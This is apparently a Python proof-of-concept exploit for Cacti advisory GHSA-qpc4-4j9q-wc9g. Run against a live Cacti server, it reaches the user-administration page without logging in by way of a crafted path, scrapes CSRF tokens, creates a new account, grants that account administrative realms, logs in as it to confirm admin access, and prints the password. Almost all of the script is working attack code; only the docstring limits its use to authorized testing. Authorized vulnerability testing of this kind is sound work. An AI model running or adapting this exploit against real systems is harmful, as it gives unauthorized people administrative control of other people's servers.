#!/usr/bin/env python3
"""Remote-target PoC for Cacti GHSA-qpc4-4j9q-wc9g (unauthenticated admin account creation).

Drives the attack against an already-running Cacti instance. Does not build a
container. Use only against systems you own / are authorized to test.
"""
import argparse
import html
import random
import re
import string
import sys

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def rnd(n=8):
    return "".join(random.choice(string.hexdigits.lower()) for _ in range(n))


def main():
    ap = argparse.ArgumentParser(description="Remote PoC for Cacti GHSA-qpc4-4j9q-wc9g")
    ap.add_argument("--target", required=True, help="Base URL of Cacti, e.g. https://host/cacti")
    ap.add_argument("--user", default="admin", help="Existing admin username (optional, for baseline)")
    ap.add_argument("--pass", dest="password_admin", default=None, help="Existing admin password")
    ap.add_argument("--marker", default=None, help="Marker account name (default: marker_<hex>)")
    ap.add_argument("--password", default=None, help="Password for marker account")
    ap.add_argument("--insecure", action="store_true", help="Disable TLS verification")
    args = ap.parse_args()

    target = args.target.rstrip("/")
    marker = args.marker or f"marker_{rnd(8)}"
    pw = args.password or f"Lab-{rnd(12)}-X!"
    verify = not args.insecure
    s = requests.Session()
    s.verify = verify

    def url(path):
        return f"{target}/{path.lstrip('/')}"

    def get(path, **kw):
        return s.get(url(path), **kw)

    def post(path, data, **kw):
        return s.post(url(path), data=data, **kw)

    def csrf(page_body):
        m = re.search(r"csrfMagicToken\s*=\s*['\"]([^'\"]+)", page_body)
        return m.group(1) if m else None

    print(f"[*] target: {target}")
    print(f"[*] marker account: {marker}")

    # 1. Baseline: user_admin.php without session.
    print("[1] baseline GET user_admin.php (no session)")
    r = get("user_admin.php")
    print(f"    HTTP {r.status_code}")
    if "login" in r.text.lower():
        print("    -> login page shown (secured baseline)")
    else:
        print("    -> WARNING: user list may already be exposed without auth")

    # 2. Attack path.
    page = "user_admin.php/logout.php/"
    print(f"[2] GET {page} (unauthenticated)")
    r = get(page, allow_redirects=True)
    print(f"    HTTP {r.status_code}")
    if "login" in r.text.lower() and "user_edit" not in r.text:
        print("    -> login required: target likely NOT vulnerable via this path")
        sys.exit(1)
    print("    -> reached user_admin without login (vulnerable path)")

    # 3. Create marker account.
    print(f"[3] creating account '{marker}'")
    tok = csrf(get(page).text)
    data = {
        "action": "save",
        "save_component_user": 1,
        "id": 0,
        "realm": 0,
        "username": marker,
        "full_name": "marker",
        "password": pw,
        "password_confirm": pw,
        "enabled": "on",
        "login_opts": 1,
        "policy_graphs": 1,
        "policy_trees": 1,
        "policy_hosts": 1,
        "policy_graph_templates": 1,
    }
    if tok:
        data["__csrf_magic"] = tok
    r = post(page, data, allow_redirects=True)
    print(f"    HTTP {r.status_code}  final={r.url}")

    # Determine new account id.
    acct_id = None
    m = re.search(r"[?&]id=(\d+)", r.url or "")
    if m:
        acct_id = m.group(1)
    if not acct_id:
        m = re.search(r"id=(\d+)", r.text)
        if m:
            acct_id = m.group(1)
    print(f"    account id: {acct_id}")

    # 4. Grant admin realms.
    if acct_id:
        print("    granting realms (Users/Groups, Console, Sites/Devices/Data, Settings/Utilities)")
        tok = csrf(get(page).text)
        data = {
            "action": "save",
            "save_component_realm_perms": 1,
            "id": acct_id,
            "tab": "realms",
            "section1": "on",
            "section3": "on",
            "section8": "on",
            "section15": "on",
        }
        if tok:
            data["__csrf_magic"] = tok
        post(page, data, allow_redirects=True)

    # 5. Verify login + admin access with a fresh session.
    print("[4] verifying login as marker account")
    s2 = requests.Session()
    s2.verify = verify
    r = s2.post(url("index.php"), data={
        "action": "login",
        "login_username": marker,
        "login_password": pw,
        "realm": "local",
    }, allow_redirects=True)
    r2 = s2.get(url("user_admin.php"), allow_redirects=True)
    if "user_edit" in r2.text:
        print(f"VULNERABLE: account '{marker}' (id={acct_id}) created and opens user administration")
        print(f"           password: {pw}")
        sys.exit(0)
    else:
        print("NOT VULNERABLE (or incomplete): marker account did not get admin access")
        print(f"           HTTP {r2.status_code}")
        sys.exit(1)


if __name__ == "__main__":
    main()